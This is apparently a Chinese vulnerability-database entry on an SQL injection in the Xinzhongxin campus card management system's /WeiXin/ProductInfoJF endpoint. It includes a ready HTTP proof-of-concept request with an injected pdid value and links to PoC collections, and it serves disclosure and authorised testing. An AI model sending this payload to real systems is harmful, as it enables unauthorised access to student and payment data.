---
title: 新中新校园卡管理系统 /ProductInfoJF SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 新中新校园卡管理系统
published: '2024-11-18'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/f22ee1b4-003a-4e92-8484-316a7a09f638
biupoc_url: https://poc.biu.life/ti/02nUi6PmOryXvwvkf6HWVIqoM1_3fUD1RTb-uPjxB8xT32Hl4FYaGd8LoT7rDk6wUnNcP3uJQ4WPWBWVxWji35u1o696zrRqZmHl37z9uSyEya1dzU35lQ
references:
- https://mrxn.net/jswz/ProductInfoJF-sqli.html
- https://www.secevery.com/toBugInfo?id=1858448795283275778
- https://mrxn.net/record/202501/page/2
- https://www.gm7.org/archives/32778
- https://github.com/Mr-xn/Penetration_Testing_POC
---

# 新中新校园卡管理系统 /ProductInfoJF SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/02nUi6PmOryXvwvkf6HWVIqoM1_3fUD1RTb-uPjxB8xT32Hl4FYaGd8LoT7rDk6wUnNcP3uJQ4WPWBWVxWji35u1o696zrRqZmHl37z9uSyEya1dzU35lQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：新中新校园卡管理系统
- **收录日期**：2024-11-18
- **PoC 状态**：Public

## 描述

SQL注入漏洞是指攻击者通过在Web应用程序的输入字段中插入恶意SQL代码，从而绕过应用程序的安全措施，直接对数据库执行非法操作。这种漏洞通常发生在应用程序未对用户输入进行充分验证和过滤的情况下，使得攻击者能够获取、修改或删除数据库中的数据，甚至可能执行服务器上的任意代码。

## PoC

```http
POST /WeiXin/ProductInfoJF HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded

pdid=-1/user--
```

独立文件：[`pocs/2024/2024_新中新校园卡管理系统-productinfojf-sql注入漏洞.http`](../../pocs/2024/2024_新中新校园卡管理系统-productinfojf-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/f22ee1b4-003a-4e92-8484-316a7a09f638
- https://mrxn.net/jswz/ProductInfoJF-sqli.html
- https://www.secevery.com/toBugInfo?id=1858448795283275778
- https://mrxn.net/record/202501/page/2
- https://www.gm7.org/archives/32778
- https://github.com/Mr-xn/Penetration_Testing_POC
